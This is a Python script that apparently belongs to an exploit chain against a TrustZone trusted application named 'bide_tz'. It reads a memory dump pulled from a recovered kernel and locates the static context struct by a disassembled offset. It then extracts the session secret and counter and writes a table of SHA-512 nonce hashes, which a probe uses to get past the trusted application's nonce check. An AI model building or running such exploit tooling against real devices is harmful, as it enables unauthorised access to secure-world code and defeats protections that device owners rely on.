#!/usr/bin/env python3
"""Turn a pulled bide_ctx.bin into the nonce-hash replay table.

The exploit's [B] stage dumps nine static `ctx` candidates from the recovered
vmlinux; the bide_tz.c one was resolved by disassembling tz_call:
`adrp x21, ...197c000; ldr x5, [x21,#0x8a0]` -> ctx base 0xffffffc00197c8a0,
with nonce_data_t { session[64]; counter u64 LE } at ctx+8.

The probe sends SHA-512(session || counter_le) for counters 0..N-1 and walks
forward while the TA answers 144 (nonce mismatch).  Counter 0 is the normal
case; the table keeps us honest if earlier calls advanced it.

Usage: python3 -I tools/bide_nonce.py /tmp/bide_ctx.bin /tmp/bide_hashes.bin
"""
import hashlib
import struct
import sys

CTX_VAOFF = 0x0197C8A0  # bide_tz.c static struct _tz_globals ctx
NCOUNTERS = 64

data = open(sys.argv[1], "rb").read()
record = None
for i in range(0, len(data) - 0x107, 0x108):
    idx, vaoff = struct.unpack("<II", data[i:i + 8])
    if vaoff == CTX_VAOFF:
        record = data[i + 8:i + 0x108]
        break
if record is None:
    sys.exit(f"ctx 0x{CTX_VAOFF:08x} not found in {sys.argv[1]} "
             f"({len(data)} bytes)")

handle = struct.unpack("<Q", record[0:8])[0]
session = record[8:8 + 64]
counter = struct.unpack("<Q", record[8 + 64:8 + 72])[0]

out = bytearray()
for c in range(NCOUNTERS):
    out += hashlib.sha512(session + struct.pack("<Q", c)).digest()
open(sys.argv[2], "wb").write(out)

print(f"handle       = 0x{handle:016x}")
print(f"session      = {session.hex()}")
print(f"kernel ctr   = {counter}")
print(f"hash[ctr {counter}] = {hashlib.sha512(session + struct.pack('<Q', counter)).hexdigest()}")
print(f"wrote {len(out)} bytes ({NCOUNTERS} hashes) -> {sys.argv[2]}")
